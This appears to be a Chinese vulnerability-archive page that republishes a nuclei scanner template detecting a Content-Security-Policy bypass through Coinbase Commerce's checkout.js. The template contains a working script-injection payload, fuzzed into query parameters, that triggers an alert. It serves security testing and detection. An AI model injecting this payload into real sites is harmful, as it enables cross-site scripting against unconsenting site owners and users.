---
title: 'coinbase-commerce-csp-bypass: Content-Security-Policy Bypass - Coinbase Commerce'
cve: ''
severity: 中危
type: ''
vendor: ''
product: Coinbase Commerce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/coinbase-commerce-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/9RWZEL-r7NArUnWax2fbSECvksIaqNETezcktwFPY_z6yA0kzRRQsxLWc91J0Wc7Kp1AKM9BnHiOgnbtofV-M6MkW8tLXtrW0hn6fXG7z1xhvIP0De3MSdo
references:
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-coinbase-commerce_26653
---

# coinbase-commerce-csp-bypass: Content-Security-Policy Bypass - Coinbase Commerce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/9RWZEL-r7NArUnWax2fbSECvksIaqNETezcktwFPY_z6yA0kzRRQsxLWc91J0Wc7Kp1AKM9BnHiOgnbtofV-M6MkW8tLXtrW0hn6fXG7z1xhvIP0De3MSdo) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Coinbase Commerce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: coinbase-commerce-csp-bypass

info:
  name: Content-Security-Policy Bypass - Coinbase Commerce
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,coinbase-commerce,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "coinbase.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: coinbase_commerce_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://commerce.coinbase.com/v1/checkout.js?onload=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "coinbase_commerce_csp_xss == true"
# digest: 4a0a004730450220022f5fb2c2561e8b400e4a1d15ab9ee596ef6e352bc738b5ecd339fca68a92d7022100fe56c58b11a41dea007b2ecda246bdc324406fd9bfd5114996c6bab146331479:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_coinbase-commerce-csp-bypass-content-security-policy-bypass-coinbase-commerce.yaml`](../../pocs/2025/2025_coinbase-commerce-csp-bypass-content-security-policy-bypass-coinbase-commerce.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/coinbase-commerce-csp-bypass.yaml
- https://pentest-tools.com/vulnerabilities-exploits/content-security-policy-bypass-via-coinbase-commerce_26653
